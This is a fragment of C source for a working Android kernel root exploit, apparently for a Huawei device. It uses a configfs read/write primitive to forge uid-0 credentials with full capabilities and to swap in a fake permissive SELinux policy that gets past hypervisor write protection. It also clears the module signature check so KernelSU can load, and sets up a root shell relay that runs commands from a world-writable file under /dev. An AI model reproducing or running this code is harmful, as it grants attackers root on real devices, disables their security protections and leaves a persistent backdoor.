              pshm->run_rc = 127;
              pshm->run_req = ++req;
              int ok = 0;
              for (int t = 0; t < 6000; t++) {
                if (pshm->run_done == req) {
                  ok = 1;
                  break;
                }
                usleep(5000);
              }
              uint32_t total = 0;
              if (ok) {
                total = pshm->run_len;
                if (total > 2000) {
                  total = 2000;
                }
                if (total) {
                  memcpy((void *)pshm->out, (const void *)pshm->run_out, total);
                }
                pshm->exit_status = pshm->run_rc;
              } else {
                pshm->exit_status = 124; /* timeout */
              }
              pshm->out_len = total;
              pshm->out_done = lastc;
            }
          } else {
            usleep(5000);
          }
        }
      }
      if (pg[0] >= 0) {
        ssize_t gr = read(pg[0], &go, 1);
        (void)gr;
        close(pg[0]);
      }
      pr_info("fk3: worker awake go=%c uid=%u euid=%u\n", go, getuid(), geteuid());
      fsync(1);
      if (go == 'G') {
        /* execve keeps the same task/pid, so the HKIP bit enrolled by the
         * unshare commit survives; no fork -> no hkip_init_task HVC for a
         * foreign pid.  The proof command uses shell builtins only (read /
         * case / echo + redirection), so it needs no fork either. */
        execl("/system/bin/sh", "sh", "-c",
              "mkdir -p /dev/.hagisk_dev; chmod 777 /dev/.hagisk_dev; "
              "echo START > /dev/.hagisk_dev/ROOT_SUCCESS; "
              "while read -r k v; do case \"$k\" in "
              "Uid:) echo \"UID=$v\" >> /dev/.hagisk_dev/ROOT_SUCCESS;; "
              "Gid:) echo \"GID=$v\" >> /dev/.hagisk_dev/ROOT_SUCCESS;; "
              "esac; done < /proc/self/status; "
              "cd /data 2>/dev/null && echo CD_DATA_OK "
              ">> /dev/.hagisk_dev/ROOT_SUCCESS; "
              "/system/bin/id > /dev/.hagisk_dev/fork_id.txt 2>&1; "
              "echo FORK_RC=$? >> /dev/.hagisk_dev/ROOT_SUCCESS; "
              "echo END >> /dev/.hagisk_dev/ROOT_SUCCESS; "
              ": > /dev/.hagisk_dev/su.out; chmod 666 /dev/.hagisk_dev/su.out; "
              ": > /dev/.hagisk_dev/su.cmd; chmod 666 /dev/.hagisk_dev/su.cmd; "
              "seen=0; while true; do "
              "n=$(wc -l < /dev/.hagisk_dev/su.cmd 2>/dev/null); "
              "[ -z \"$n\" ] && n=0; "
              "if [ \"$n\" -gt \"$seen\" ]; then "
              "sed -n \"$((seen+1)),${n}p\" /dev/.hagisk_dev/su.cmd "
              "> /dev/.hagisk_dev/su.pending; "
              "while IFS= read -r c; do "
              "echo \"## $c\" >> /dev/.hagisk_dev/su.out; "
              "/system/bin/sh -c \"$c\" >> /dev/.hagisk_dev/su.out 2>&1; "
              "echo \"## rc=$?\" >> /dev/.hagisk_dev/su.out; "
              "done < /dev/.hagisk_dev/su.pending; seen=$n; fi; sleep 1; done",
              (char *)NULL);
        pr_info("fk3: exec errno=%d\n", errno);
        fsync(1);
      }
      for (;;) {
        pause();
      }
    }

    if (pw[1] >= 0) {
      close(pw[1]);
    }
    if (pg[0] >= 0) {
      close(pg[0]);
    }
    struct fk3_ready rr;
    memset(&rr, 0, sizeof(rr));
    ssize_t rr_ret = -1;
    if (pw[0] >= 0) {
      rr_ret = read(pw[0], &rr, sizeof(rr));
      close(pw[0]);
    }
    pr_info("fk3: parent_fork=%d(%d) ready=%zd pid=%d unshare=%d(%d)\n", (int)w,
            fork_errno, rr_ret, (int)rr.pid, (int)rr.ur_ret, (int)rr.ur_errno);

    int patched = 0;
    uint64_t readback_uid = 0xdeadbeef;
    uint64_t orig_sec = 0;
    uintptr_t fobj_p = page_base + 0x2200;
    if (rr_ret == (ssize_t)sizeof(rr) && rr.pid > 0) {
      uint64_t real_jar = 0;
      configfs_read_once(fd, canon_addr(CRED_JAR_SYM), &real_jar, sizeof(real_jar));
      uintptr_t fobj = fobj_p;
      configfs_read_once(fd, fobj + CRED_SECURITY_OFF, &orig_sec, sizeof(orig_sec));
      /* The worker has to reach gid 0 through setresgid(), which
       * requires the inherited (shell) security blob again afterwards.  Stash
       * the pre-SVC_SID pointer in our page so the worker can restore it. */
      if (orig_sec && (orig_sec >> 48) == 0xffffULL) {
        configfs_write_once(fd, page_base + 0x2600, &orig_sec, sizeof(orig_sec));
        pr_info("gid0: stashed original security=%016llx\n",
                (unsigned long long)orig_sec);
      }
      uint64_t hdr[3] = {0, 0, 0};
      configfs_read_once(fd, fobj, hdr, sizeof(hdr));
      pr_info("fk3: fobj usage=%u uid=%u uid2=%u\n", (unsigned)hdr[0],
              (unsigned)(hdr[0] >> 32), (unsigned)hdr[1]);
      uint64_t caps = 0x000001ffffffffffULL;
      uint64_t init_ns = 0;
      configfs_read_once(fd, canon_addr(INIT_CRED) + CRED_USER_NS_OFF, &init_ns,
                         sizeof(init_ns));
      uint32_t big = 0x40000000u;
      configfs_write_once(fd, fobj + CRED_UID_OFF, &big, 4);
      configfs_write_once(fd, fobj + CRED_CAP_INHERITABLE_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_PERMITTED_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_EFFECTIVE_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_BSET_OFF, &caps, 8);
      configfs_write_once(fd, fobj + CRED_CAP_AMBIENT_OFF, &caps, 8);
      if (init_ns) {
        configfs_write_once(fd, fobj + CRED_USER_NS_OFF, &init_ns, 8);
      }
      uint64_t z4 = 0;
      /* Only the uid family is zeroed here; the gid transition is driven by
       * the worker's setresgid() commit, so a gid-0 cred is never paired with
       * a clear gid bit. */
      ssize_t u4, uc, u14, u1c;
      u4 = configfs_write_once(fd, fobj + 0x04, &z4, 4);
      uc = configfs_write_once(fd, fobj + 0x0c, &z4, 4);
      u14 = configfs_write_once(fd, fobj + 0x14, &z4, 4);
      u1c = configfs_write_once(fd, fobj + 0x1c, &z4, 4);

      uint64_t ns_back = 0;
      configfs_read_once(fd, fobj + 0x88, &ns_back, 8);
      configfs_read_once(fd, fobj + 0x04, &readback_uid, 8);
      pr_info("fk3: patch uid=%zd/%zd/%zd/%zd userns=%016llx want=%016llx "
              "uidgid_back=%016llx\n",
              u4, uc, u14, u1c, (unsigned long long)ns_back, (unsigned long long)init_ns,
              (unsigned long long)readback_uid);
      patched = (u4 > 0 && u14 > 0);
    }
    /* Let the worker fork the relay now that fobj carries uid 0; otherwise the
     * relay inherits a private copy of the pre-patch cred (uid 65534). */
    if (svc_mode && pshm) {
      pshm->gid0_orig_sec = orig_sec;
      pshm->gid0_stage = 0;
      /* ANA-AN00 sweep: which object did the fake cred_jar actually hand out?
       * fobj (page+0x2200) is NOT the worker's live cred (a 4321 poke there is
       * invisible to its getuid()), so stamp every 0x10-aligned candidate base
       * in 0x2200..0x2600 with a distinct uid and let the worker's getuid()
       * name the offset.  Every address below is inside our own payload page,
       * so the writes cannot touch anything the kernel still needs. */
      /* Only when explicitly asked: the tags leave uid=4100 (not 0) behind, and
       * a non-root uid with full caps is exactly what HKIP's
       * hkip_check_xid_root/hkip_update_xid_root punishes. */
      if (getenv("ANA_SWEEP")) {
        int written = 0;
        for (uintptr_t off = 0x2200; off < 0x2600; off += 0x10) {
          uint32_t tag = 4100u + (uint32_t)((off - 0x2200) / 0x10);
          /* uid is at cred+0x04 (getuid: LDR W1,[X8,#4]); CRED_UID_OFF is 0x00
           * on this target and is used as the usage field elsewhere. */
          if (configfs_write_once(fd, page_base + off + 0x04UL, &tag, 4) == 4)
            written++;
        }
        pr_info("rootsvc: ana uid-sweep wrote=%d tags 4100..%u\n", written,
                4100u + (uint32_t)((0x2600 - 0x2200) / 0x10) - 1u);
        fsync(1);
      }
      /* Runtime check of the gid hook chain: offline the image has ZERO static
       * registrations on &security_hook_heads.task_fix_setgid (0x2620d08), so
       * the only way __sys_setresgid can return a hook's value is a DYNAMIC
       * registration at boot.  Read the head (image .data, safe) and, if
       * non-empty, the first node's hook (+0x18) and lsm name (+0x20). */
      {
        uint64_t head = 0, hook = 0, lsm = 0;
        char lname[24] = {0};
        if (configfs_read_once(fd, kaslr_base + 0x2620d08ULL, &head, 8) == 8 && head) {
          configfs_read_once(fd, (uintptr_t)head + 0x18, &hook, 8);
          configfs_read_once(fd, (uintptr_t)head + 0x20, &lsm, 8);
          if (lsm) configfs_read_once(fd, (uintptr_t)lsm, lname, 23);
          pr_info("rootsvc: ana gid-hook head=%016llx hook_off=0x%llx lsm=%s\n",
                  (unsigned long long)head, (unsigned long long)(hook - kaslr_base), lname);
        } else {
          pr_info("rootsvc: ana gid-hook chain EMPTY (head=%016llx)\n",
                  (unsigned long long)head);
        }
        fsync(1);
      }
      pshm->go = 1;
      pr_info("fk3: go uid=%u gid=%u (worker starts gid0 hand-off)\n", getuid(),
              getgid());
      fsync(1);
    }

    if (svc_mode && patched && pshm) {
      unsigned svc_sid = 810; /* u:r:vold:s0: /data dir+file read, exec */
      const char *sv = getenv("SVC_SID");
      if (sv && *sv) {
        svc_sid = (unsigned)strtoul(sv, NULL, 0);
      }
      /* The fabricated task_security_struct is referenced by cred->security.
       * Keep it in the persistent .bss scratch too: even if the worker is
       * SIGKILLed by init's adbd cgroup kill, this memory is never freed, so
       * no put_cred_rcu -> security_cred_free -> kfree(page) can happen. */
      uintptr_t scratch = hvc3_scratch(fd);
      uintptr_t tsec = scratch ? (scratch + SCR_TSEC_OFF) : (page_base + 0x2400);
      /* SVC_FINAL_INIT=1: keep the fake blob (all u32 = svc_sid) as the final
       * cred->security instead of restoring the inherited shell blob, so the
       * relay/worker stay in that domain.  With svc_sid=73 this yields
       * u:r:init:s0; exec_sid==sid also forces init on execve (no transition
       * to shell).  Default keeps the old shell-SID behaviour. */
      const char *env_fi = getenv("SVC_FINAL_INIT");
      int keep_final_sid = env_fi && strcmp(env_fi, "0") != 0;
      /* wait until the worker's shell-SID relay has forked (its creds are a
       * copy taken before we switch fobj->security). */
      pr_info("rootsvc: relay_ready=%u, installing sid=%u\n", (unsigned)pshm->relay_ready,
              svc_sid);
      fsync(1);
      /* Policy facts verified from the shipped CIL:
       *   - init has ZERO (file ... execute_no_trans) allow rules for any type
       *   - there is no (type_transition init <x> process init)
       * So an init-domain execve only passes because hvc3_fake_policydb
       * (below) redirects selinux_state.policy to our fake policydb whose
       * permissive_map covers EVERY type: the kernel still performs the real
       * type_transitions, but every landing domain computes permissive.
       * exec_sid=0 here: no transition override -- children follow the real
       * type_transitions (shell/toolbox), whose DISPLAY names hvc3 renames
       * via the fake policydb's sym_val_to_name[SYM_TYPES] copy when
       * SVC_CTX_NAME is on (see hvc3_custom_ctx). */
      uint32_t lbs_cred = 0;
      configfs_read_once(fd, canon_addr(KIMAGE_TEXT_BASE + 0x2621088ULL), &lbs_cred,
                         sizeof(lbs_cred));
      if (lbs_cred > 0x28) {
        lbs_cred = 0;
      }
      unsigned char blob[0x40];
      memset(blob, 0, sizeof(blob));
      put32(blob, lbs_cred + 0, svc_sid); /* osid     */
      put32(blob, lbs_cred + 4, svc_sid); /* sid      */
      put32(blob, lbs_cred + 8, 0);       /* exec_sid */
      configfs_write_once(fd, tsec, blob, sizeof(blob));
      pr_info("rootsvc: tsec blob lbs=%u osid/sid=%u exec_sid=0\n", lbs_cred, svc_sid);
      fsync(1);
      uint64_t tsp = (uint64_t)tsec;
      configfs_write_once(fd, fobj_p + 0x78, &tsp, sizeof(tsp));
      /* Immortalize the fake cred: prepare_creds() below resets usage, but if
       * anything kills this task before that, put_cred() must never reach
       * security_cred_free()/kfree() on our blob. */
      uint32_t immortal = 0x40000000u;
      ssize_t iw = configfs_write_once(fd, fobj_p, &immortal, sizeof(immortal));
      if (iw != (ssize_t)sizeof(immortal) && scratch) {
        /* Cannot pin the cred: fall back to the old held-page blob so kfree
         * would at least hit a page (no better), and keep going. */
        uintptr_t ptsec = page_base + 0x2400;
        configfs_write_once(fd, ptsec, blob, sizeof(blob));
        uint64_t pts = (uint64_t)ptsec;
        configfs_write_once(fd, fobj_p + 0x78, &pts, sizeof(pts));
        tsec = ptsec;
        tsp = pts;
        pr_warning("rootsvc: cred usage write failed -> page-tsec (UNSAFE)\n");
      }
      pr_info("rootsvc: tsec=%016llx immortal_usage=0x%x (write=%zd)\n",
              (unsigned long long)tsec, immortal, (ssize_t)iw);

      /* Scan sidtab safely to obtain exact runtime SIDs */
      struct resolved_sids rs;
      scan_sidtab(fd, &rs);

      /* Identity probe: if the worker's live cred is fobj, this uid lands in it
       * and the worker's pre-setresgid getuid() reports it back. */
      {
        uint32_t probe_uid = 4321;
        ssize_t pw = configfs_write_once(fd, fobj_p + CRED_UID_OFF, &probe_uid, 4);
        pr_info("rootsvc: ana uid-probe write=%zd fobj=%016zx value=4321\n", pw, fobj_p);
        fsync(1);
      }
      /* REAL enforcement-layer permissions.  The selinux_pool (policydb,
       * permissive_map, avtab) is Stage-2 write-protected by the HKIP
       * hypervisor (verified: alias writes are silently dropped, direct
       * pool-VA writes Oops 9600004f) -- pool edits are impossible.
       * Strategy (hvc3): copy the policydb header into our own writable
       * page with a DENSE permissive ebitmap, redirect selinux_state.policy
       * (.data, writable) at the fake, and flush the AVC cache so every
       * future decision is recomputed through our permissive bits.
       * The threshold pin below stops LRU churn of the (now permissive)
       * cached decisions.
       *
       * ORDERING: this MUST run before pshm->svc_go below.  Both the gid0
       * worker (fops.c:755) and the service worker (fops.c:1093) block on
       * svc_go, and it is the worker's setresgid() that the SELinux
       * task_fix_setgid hook vetoes with EPERM.  Installing the fake
       * policydb first means every decision taken after svc_go is computed
       * permissive, so the hook allows the gid transition.  Previously this
       * block ran after the gid0 r1/r2 hand-off had already come back
       * EPERM, so the gid bit was never set. */
      const char *perm_env = getenv("SVC_PERM");
      int perm_on = !perm_env || strcmp(perm_env, "0") != 0;
      uint64_t pol_ptr = 0;
      {
        uintptr_t st_a = canon_addr(KIMAGE_TEXT_BASE + SELINUX_STATE_OFF);
        configfs_read_once(fd, st_a + SELINUX_POLICY_OFF, &pol_ptr, 8);
      }
      if (perm_on) {
        /* SVC_HVC3 (default ON): fake-policydb redirect -- the working
         * real-permission path (init + toolbox/shell/su permissive). */
        const char *h3e = getenv("SVC_HVC3");
        if ((!h3e || strcmp(h3e, "0") != 0) && rs.init_type && pol_ptr &&
            (pol_ptr >> 48) == 0xffffULL) {
          hvc3_fake_policydb(fd, page_base, pol_ptr, rs.init_type);
        }
        /* detach the dangling pi_blocked_on so no future PI walk can
         * re-enter our consumed fake tree */
        /* PI cleanup needs a raw write to task_struct (a slab object):
         * the hvc/configfs path IS copy_to_user -> HARDENED_USERCOPY BUG
         * (pstore 382s usercopy_abort).  Only the EL1 ret-chain (SVC_HVC)
         * can do it; keep it opt-in until that path is re-enabled. */
        const char *pce = getenv("SVC_PI_CLEAN");
        if (pce && strcmp(pce, "1") == 0)
          hvc3_pi_cleanup(fd, page_base, g_exp64_pid);
        pr_success("rootsvc: hvc3 permissive live tsec=%016llx init=%u\n",
                   (unsigned long long)tsec, svc_sid);
        pshm->perm_ok = 1;
        fsync(1);
      }

      /* KSU late-load: open the module-signature gate.
       * Huawei inlined module_sig_check() into load_module() (IDA 0x236774).
       * The code at 0x2367bc..0x236834 compares the last 28 bytes with
       * "~Module signature appended~\n"; ANY nonzero finit_module flag, a
       * short image, or a missing marker branches to the "unsigned module"
       * path at 0x236838, which then does LDRB sig_enforce; CBNZ -> return
       * -129 (EKEYREJECTED).  So the flags trick cannot bypass signing here;
       * the single byte at 0x3834858 is the only gate.
       * kernel/module.c:289 (this exact tree) declares it as a plain
       * `static bool` (module_param bool_enable_only), i.e. .data and NOT
       * __ro_after_init -- writable, and the sysfs setter refuses to clear it
       * (-EROFS), so a byte write is the only way.
       * After the gate, 0x236868 walks the security_locked_down hook list
       * (head 0x2621040) with arg 1 (LOCKDOWN_MODULE_SIGNATURE); print the
       * head so a lockdown LSM cannot be mistaken for a signature failure. */
      if (getenv("KSU_LATE")) {
        uint8_t se_before = 0xff, se_after = 0xff, zero = 0;
        configfs_read_once(fd, kaslr_base + 0x3834858ULL, &se_before, 1);
        configfs_write_once(fd, kaslr_base + 0x3834858ULL, &zero, 1);
        configfs_read_once(fd, kaslr_base + 0x3834858ULL, &se_after, 1);
        uint32_t mdis = 0;
        configfs_read_once(fd, kaslr_base + 0x3df5c14ULL, &mdis, 4);
        uint64_t ld_head = 0;
        configfs_read_once(fd, kaslr_base + 0x2621040ULL, &ld_head, 8);
        char lname[24] = {0};
        if (ld_head) {
          uint64_t lsm = 0;
          configfs_read_once(fd, (uintptr_t)ld_head + 0x20, &lsm, 8);
          if (lsm) configfs_read_once(fd, (uintptr_t)lsm, lname, 23);
        }
        pr_success("ksu: sig_enforce %u->%u modules_disabled=%u lockdown_head=%016llx "
                   "lsm=%s\n",
                   (unsigned)se_before, (unsigned)se_after, mdis,
                   (unsigned long long)ld_head, ld_head ? lname : "-");
        fsync(1);
        /* NOTE: the actual finit_module() call lives in the WORKER (see the
         * "KSU late-load" block after the svc_go wait).  This parent process
         * still runs on the original shell cred -- uid 2000, CapEff=0 -- so a
         * probe here only ever proves may_init_module()'s capable() check:
         * v11 called finit_module() on junk.bin and on the real .ko from here
         * and both came back -1/EPERM, while the signature gate was already
         * open (1->0, lockdown head 0).  The fake cred with CAP_FULL_SET is
         * committed in the worker, so only the worker can load a module. */
      }

      /* ---- linear-alias writability probe (KSU_ALIAS) ---------------------
       * kprobes are not compiled into this kernel (ikconfig: "# CONFIG_KPROBES
       * is not set"; IDA has no register_probe symbol), so KernelSU's arm64
       * hook backend cannot exist.  The only alternative is a manual hook, i.e.
       * patching text/rodata, which the image mapping refuses.  arm64 does map
       * RAM (including the kernel image) in the linear map, so what matters is
       * whether that alias is writable:
       *     __pa(x) = x - kimage_voffset     (arch/arm64/include/asm/memory.h)
       *     alias   = PAGE_OFFSET + __pa(x) - memstart_addr
       * Both variables are exported and their offsets are known
       * (0x2620388 / 0x2620378).  PAGE_OFFSET is the compile-time constant
       * because page_offset_base does not exist (RANDOMIZE_MEMORY off,
       * VA_BITS=39).  memstart_addr is legitimately 0 here: __pa(_text) =
       * _text - kivo = 0x80000 matches kaslr_base - kivo exactly.
       * Safety interlock: only write when the alias READ matches the image read
       * byte-for-byte, and only write the identical bytes back, so a wrong
       * formula can never corrupt unrelated memory.
       * This runs in the parent on purpose: it needs only the configfs write
       * primitive (no capability, no syscall), and it must finish before the
       * gid0/fake-jar stage, which is where most attempts die. */
      if (getenv("KSU_ALIAS")) {
        uint64_t kivo = 0, memstart = 0;
        configfs_read_once(fd, kaslr_base + 0x2620388ULL, &kivo, 8);
        configfs_read_once(fd, kaslr_base + 0x2620378ULL, &memstart, 8);
        uintptr_t tv = (uintptr_t)(kaslr_base + 0x2d351d2ULL); /* "vermagic" */
        unsigned char ia[16], ab[16];
        memset(ia, 0, sizeof(ia));
        memset(ab, 0, sizeof(ab));
        ssize_t ri = configfs_read_once(fd, tv, ia, 16);
        int alias_ok = 0;
        uintptr_t av = 0;
        ssize_t ra = -1;
        int same = 0;
        if (kivo && (kivo >> 48) == 0xffffULL) {
          av = (uintptr_t)(0xffffffc000000000ULL + (tv - kivo) - memstart);
          if ((av >> 48) == 0xffffULL) {
            ra = configfs_read_once(fd, av, ab, 16);
            same = (ra == 16 && memcmp(ia, ab, 16) == 0);
            alias_ok = 1;
          }
        }
        pr_info("ksu(alias): kivo=%016llx memstart=%016llx img=%016zx alias=%016zx "
                "ri=%zd ra=%zd same=%d\n",
                (unsigned long long)kivo, (unsigned long long)memstart, tv, av, ri,
                ra, same);
        pr_info("ksu(alias): img=\"%.16s\" ali=\"%.16s\"\n", ia, ab);
        fsync(1);
        if (alias_ok && same) {
          ssize_t w = configfs_write_once(fd, av, ia, 16);
          if (w == 16) {
            pr_success("ksu(alias): identical 16B write via alias OK -> ALIAS WRITABLE\n");
          } else {
            pr_warning("ksu(alias): alias write returned %zd (not writable)\n", w);
          }
          fsync(1);
        } else {
          pr_warning("ksu(alias): formula/read check failed, write skipped\n");
          fsync(1);
        }
      }

      pshm->svc_go = 1;
      pr_success("rootsvc: service sid=%u installed (uid=0, relay+worker)\n", svc_sid);
      fsync(1);
      {
        /* Drive the two-phase cred_jar hand-off. */
        uint64_t real_jar = 0;
        for (int t = 0; t < 2000 && pshm->gid0_stage < 1; t++) {
          usleep(5000);
        }
        pr_info("rootsvc: worker stage=%u setresgid=%d errno=%d uid=%u gid=%u "
                "(pre uid=%u gid=%u res=%u/%u/%u gid=%u/%u/%u)\n",
                (unsigned)pshm->gid0_stage, (int)pshm->gid0_sg, errno,
                (unsigned)pshm->gid0_uid, (unsigned)pshm->gid0_gid,
                (unsigned)pshm->dbg_pre_uid, (unsigned)pshm->dbg_pre_gid,
                (unsigned)pshm->dbg_res[0], (unsigned)pshm->dbg_res[1],
                (unsigned)pshm->dbg_res[2], (unsigned)pshm->dbg_res[3],
                (unsigned)pshm->dbg_res[4], (unsigned)pshm->dbg_res[5]);
        pr_info("rootsvc: ana A=%d/0x%x C=%d/0x%x D=%d/0x%x (rc/errno)\n",
                (int)(pshm->dbg_sg3[0] & 0xffff), (unsigned)pshm->dbg_sg3[0] >> 16,
                (int)(pshm->dbg_sg3[1] & 0xffff), (unsigned)pshm->dbg_sg3[1] >> 16,
                (int)(pshm->dbg_sg3[2] & 0xffff), (unsigned)pshm->dbg_sg3[2] >> 16);
        /* ana_dump_worker_task_cred() reads task_struct->cred through the
         * hvc/configfs path, i.e. copy_to_user on a slab object; it has
         * hard-dropped this device (USB gone, panic) on every attempt.  The
         * information it printed is now fully covered by the userspace-side
         * gid0 and dbg fields above (which already show pre uid/gid and the
         * A/C/D results), so keep it strictly opt-in. */
        if (getenv("ANA_TCRED")) {
          ana_dump_worker_task_cred(fd, (int)rr.pid, fobj_p);
        }
        fsync(1);
        int armed = gid0_arm_fake_jar(fd, &real_jar);
        if (armed) {
          /* signal FIRST: no log/fsync between arm and gid_r1 -- the
           * window stays open until the worker's cred is allocated and
           * restored below. */
          pshm->gid_r1 = 1;
          pr_info("rootsvc: arm=%d real_jar=%016llx orig_sec=%016llx\n", armed,
                  (unsigned long long)real_jar, (unsigned long long)orig_sec);
          if (keep_final_sid) {
            uint64_t tsp2 = (uint64_t)tsec;
            configfs_write_once(fd, fobj_p + 0x78, &tsp2, sizeof(tsp2));
            uint64_t rj = real_jar;
            configfs_write_once(fd, canon_addr(CRED_JAR_SYM), &rj, sizeof(rj));
            pr_success("rootsvc: fobj->security=tsec sid=%u (instant rj restore)\n",
                       svc_sid);
            for (int t = 0; t < 100000 && !pshm->gid_r1_done; t++) {
              usleep(100);
            }
            /* The r1 commit rewrote fobj via prepare_creds(): re-install both
             * the sid blob and the immortal usage on the LIVE cred.  Only then
             * may the worker be killed without a put_cred -> kfree(.bss). */
            uint64_t tsp3 = (uint64_t)tsec;
            configfs_write_once(fd, fobj_p + 0x78, &tsp3, sizeof(tsp3));
            configfs_write_once(fd, fobj_p, &immortal, sizeof(immortal));
            pr_success("rootsvc: live cred pinned tsec=%016llx usage=0x%x\n",
                       (unsigned long long)tsec, immortal);
            pshm->gid_r2 = 1;
            for (int t = 0; t < 2000 && !pshm->gid_r2_done; t++) {
              usleep(5000);
            }
            pr_info("rootsvc: init-mode r2 real-cred commit rs=%d uid=%u\n",
                    (int)pshm->gid0_rs, (unsigned)pshm->gid0_uid);
          } else {
            /* Tight poll: the fake-jar window stays open until r1_done +
             * restore; a foreign CPU allocating a cred here walks the fake
             * cpu_slab and panics.  100us granularity, not 5ms. */
            for (int t = 0; t < 100000 && !pshm->gid_r1_done; t++) {
              usleep(100);
            }
            gid0_finish_fake_jar(fd, real_jar, (uintptr_t)orig_sec, fobj_p);
            /* Same pin for the non-init mode: the r2 commit puts the old
             * (page-backed) fobj cred, which must not reach kmem_cache_free. */
            configfs_write_once(fd, fobj_p, &immortal, sizeof(immortal));
            pshm->gid_r2 = 1;
            for (int t = 0; t < 2000 && !pshm->gid_r2_done; t++) {
              usleep(5000);
            }
          }
          pr_info("rootsvc: final security=%s (blob kept=%d, tsec=%016llx)\n",
                  keep_final_sid ? (pshm->gid0_rs ? "real-blob"
                                                  : (scratch ? "bss-tsec" : "page-tsec"))
                                 : "orig",
                  keep_final_sid ? 1 : 0, (unsigned long long)tsec);
        }
        for (int t = 0; t < 1200 && !pshm->relay_ready; t++) {
          usleep(5000);
        }
        pr_success("rootsvc: ready armed=%d setresgid=%d setgroups=%d recommit=%d "
                   "uid=%u gid=%u relay=%u (stage2 mode, avc path removed)\n",
                   armed, (int)pshm->gid0_sg, (int)pshm->gid0_gr, (int)pshm->gid0_rs,
                   (unsigned)pshm->gid0_uid, (unsigned)pshm->gid0_gid,
                   (unsigned)pshm->relay_ready);
        fsync(1);

        /* NOTE: the fake-policydb (permissive) install has been moved ABOVE
         * pshm->svc_go, so that it is live before either worker calls
         * setresgid().  See the "ORDERING" comment there. */
      }
      root_child_done = 1;
      atomic_store(&cfi_stage_done, 1);
      SYSCHK(close(fd));
      return 1;
    }

    char go = patched ? 'G' : 'N';
    if (pg[1] >= 0) {
      ssize_t gw = write(pg[1], &go, 1);
      (void)gw;
      close(pg[1]);
    }
    pr_info("fk3: released go=%c\n", go);
    fsync(1);

    char rbuf[256];
    memset(rbuf, 0, sizeof(rbuf));
    int got = 0;
    for (int t = 0; t < 50; t++) {
      int rf = open("/dev/.hagisk_dev/ROOT_SUCCESS", O_RDONLY);
      if (rf >= 0) {
        ssize_t rn = read(rf, rbuf, sizeof(rbuf) - 1);
        close(rf);
        if (rn > 0) {
          got = 1;
          break;
        }
      }
      usleep(100000);
    }
    pr_success("fk3: ROOT_SUCCESS read=%d content=\"%s\"\n", got, rbuf);
    if (got && (strstr(rbuf, "UID=0") || strstr(rbuf, "uid=0"))) {
      root_child_done = 1;
      pr_success("fk3: REAL uid=0 verified on device\n");
    }
    atomic_store(&cfi_stage_done, 1);
    SYSCHK(close(fd));
    return 1;
  }

  pr_info("cfi step: pipe/root stage\n");
  int installed = 0;
  pipe_stage_attempts = 0;

  if (!installed) {
    pr_info("cfi step: root install via configfs primitives\n");
    installed = install_android_root(fd);
    if (!installed) {
      /* Structural blocker: retrying inside the same process only piles up
       * KernelSnitch sprays and parked children until the device panics. */
      pr_warning("cfi: root stage blocked, aborting route (no retry)\n");
      atomic_store(&exploit_abort, 1);
    }
  }

  if (!installed) {
    cfi_last_step = 8;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t after = 0;
  ssize_t ra = configfs_read_once(fd, misc_fops, &after, sizeof(after));
  fops_after = after;
  if (ra != (ssize_t)sizeof(after) || after != canon_addr(ASHMEM_FOPS)) {
    cfi_last_step = 6;
    cfi_last_errno = errno;
    goto fail;
  }

  uint64_t null_owner = 0;
  ssize_t owner = configfs_write_once(fd, fake_fops, &null_owner, sizeof(null_owner));
  cfi_owner_ret = owner;
  SYSCHK(close(fd));
  if (owner == (ssize_t)sizeof(null_owner) && restore == (ssize_t)sizeof(original_fops)) {
    cfi_last_step = 0;
    cfi_last_errno = 0;
    atomic_store(&cfi_stage_done, 1);
    return 1;
  }
  cfi_last_step = 7;
  cfi_last_errno = errno;
  return 0;

fail:
  if (cfi_attempts >= CFI_MAX_ATTEMPTS) {
    pr_warning("cfi: hit CFI_MAX_ATTEMPTS=%d, stopping route\n", CFI_MAX_ATTEMPTS);
    atomic_store(&exploit_abort, 1);
  }
  pr_warning("cfi stage failed step=%d errno=%d dirty=%d can_read_back=%d "
             "write_ret=%zd restore_ret=%zd owner_ret=%zd attempts=%d\n",
             cfi_last_step, cfi_last_errno, dirty, can_read_back, cfi_write_ret,
             cfi_restore_ret, cfi_owner_ret, cfi_attempts);
  /* dirty only tracks THIS stage's write; the exp64 chain already installed
   * fake_fops into ashmem_misc.fops before CFI ever ran (g_exp64_pid set on
   * chain completion).  A step-4 ENOTTY with dirty=0 left the fake table
   * live -> vendor HAL opened /dev/ashmem -> try_module_get(garbage owner)
   * -> Oops panic (pstore 170s).  Restore whenever the chain landed. */
  int restore_ok = not_hijacked || !(dirty || g_exp64_pid > 0);
  if (!restore_ok) {
    uint64_t original_fops_fail = canon_addr(ASHMEM_FOPS);
    /* A single pwrite occasionally returns EINVAL after the failed chain
     * (stale forged buffer); retry a few times before declaring poison. */
    for (int i = 0; i < 3 && !restore_ok; i++) {
      errno = 0;
      cfi_restore_ret = configfs_write_once(fd, misc_fops, &original_fops_fail,
                                            sizeof(original_fops_fail));
      if (cfi_restore_ret == (ssize_t)sizeof(original_fops_fail)) {
        restore_ok = 1;
      } else {
        usleep(1000);
      }
    }
    pr_warning("cfi fail-path restore misc_fops=%016zx <- %016llx ret=%zd "
               "errno=%d ok=%d\n",
               misc_fops, (unsigned long long)original_fops_fail, cfi_restore_ret, errno,
               restore_ok);
    if (can_read_back && restore_ok) {
      uint64_t after_fail = 0;
      if (configfs_read_once(fd, misc_fops, &after_fail, sizeof(after_fail)) ==
          (ssize_t)sizeof(after_fail)) {
        fops_after = after_fail;
        if (after_fail != original_fops_fail) {
          restore_ok = 0;
        }
      }
    }
    /* Even on failure make the fake table itself harmless for any file that
     * was opened while it was installed: a NULL owner makes try_module_get()
     * a no-op (the old pstore 170s Oops). */
    uint64_t null_owner_fail = 0;
    cfi_owner_ret =
        configfs_write_once(fd, fake_fops, &null_owner_fail, sizeof(null_owner_fail));
  }
  if (!restore_ok) {
    pr_warning("cfi restore failed: misc_fops left patched; no retry this "
               "boot\n");
    cfi_restore_failed = 1;
    /* Hard stop: the cfi_thread loops until exploit_abort or success.  With
     * misc_fops still patched, another iteration would open /dev/ashmem on a
     * NULL/garbage f_op and die in filp_close (CFI -> blackbox reboot). */
    atomic_store(&exploit_abort, 1);
  }
  SYSCHK(close(fd));
  return 0;
}
